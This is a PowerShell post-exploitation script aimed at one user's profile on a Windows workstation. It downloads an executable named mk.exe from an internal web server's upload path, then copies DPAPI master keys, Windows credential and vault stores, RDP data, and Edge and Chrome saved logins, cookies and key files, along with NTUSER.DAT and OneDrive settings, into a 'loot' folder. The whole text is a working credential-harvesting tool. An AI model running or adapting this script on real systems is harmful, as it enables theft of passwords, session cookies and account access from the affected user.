$ErrorActionPreference='SilentlyContinue'
$L='C:\Temp\loot\ws02'; New-Item -ItemType Directory -Force $L | Out-Null
$U='C:\Users\a.berg'
"=== REACH"; (Test-NetConnection -ComputerName 10.10.1.20 -Port 80 -InformationLevel Quiet)
"=== STAGE"
New-Item -ItemType Directory -Force C:\Temp | Out-Null
if(-not(Test-Path C:\Temp\mk.exe)){ try{ Invoke-WebRequest -UseBasicParsing 'http://10.10.1.20/uploads/kyc/CUS-777777/mk.exe' -OutFile C:\Temp\mk.exe }catch{ "dlfail $($_.Exception.Message)" } }
if(Test-Path C:\Temp\mk.exe){ "mk " + (Get-Item C:\Temp\mk.exe).Length }
# collect profile artifacts
$S='S-1-5-21-2125119760-3374649821-188723107-1114'
$dirs=@("$U\AppData\Roaming\Microsoft\Protect\$S","$U\AppData\Roaming\Microsoft\Credentials","$U\AppData\Local\Microsoft\Credentials","$U\AppData\Local\Microsoft\Vault","$U\AppData\Roaming\Microsoft\Vault","$U\AppData\Local\Microsoft\OneDrive\settings","$U\AppData\Roaming\Microsoft\OneDrive","$U\AppData\Local\Microsoft\Terminal Server Client","$U\AppData\Roaming\Microsoft\Windows\Recent\AutomaticDestinations")
foreach($d in $dirs){ if(Test-Path $d){ $n=($d -replace '[:\\]','_'); robocopy $d "$L\$n" /E /R:1 /W:1 /NFL /NDL /NP /NJH /NJS | Out-Null } }
$files=@("$U\AppData\Local\Microsoft\Edge\User Data\Local State","$U\AppData\Local\Microsoft\Edge\User Data\Default\Login Data","$U\AppData\Local\Microsoft\Edge\User Data\Default\Login Data For Account","$U\AppData\Local\Microsoft\Edge\User Data\Default\Network\Cookies","$U\AppData\Local\Microsoft\Edge\User Data\Default\Preferences","$U\AppData\Local\Microsoft\Edge\User Data\Default\Web Data","$U\AppData\Local\Google\Chrome\User Data\Local State","$U\AppData\Local\Google\Chrome\User Data\Default\Login Data","$U\AppData\Local\Google\Chrome\User Data\Default\Network\Cookies","$U\NTUSER.DAT","$U\AppData\Local\Microsoft\OneDrive\settings\Personal\global.ini")
foreach($f in $files){ if(Test-Path $f){ $n=($f -replace '[:\\]','_'); Copy-Item -Force -LiteralPath $f -Destination "$L\$n" } }
# OneDrive folders whole
robocopy "$U\AppData\Local\Microsoft\OneDrive" "$L\OneDriveLocal" /E /R:1 /W:1 /NFL /NDL /NP /NJH /NJS /XD "setup" "logs" | Out-Null
"=== FILES"; Get-ChildItem $L -Recurse -File | % { "{0}  {1}" -f $_.Length,$_.FullName.Replace($L,'') } | Sort-Object
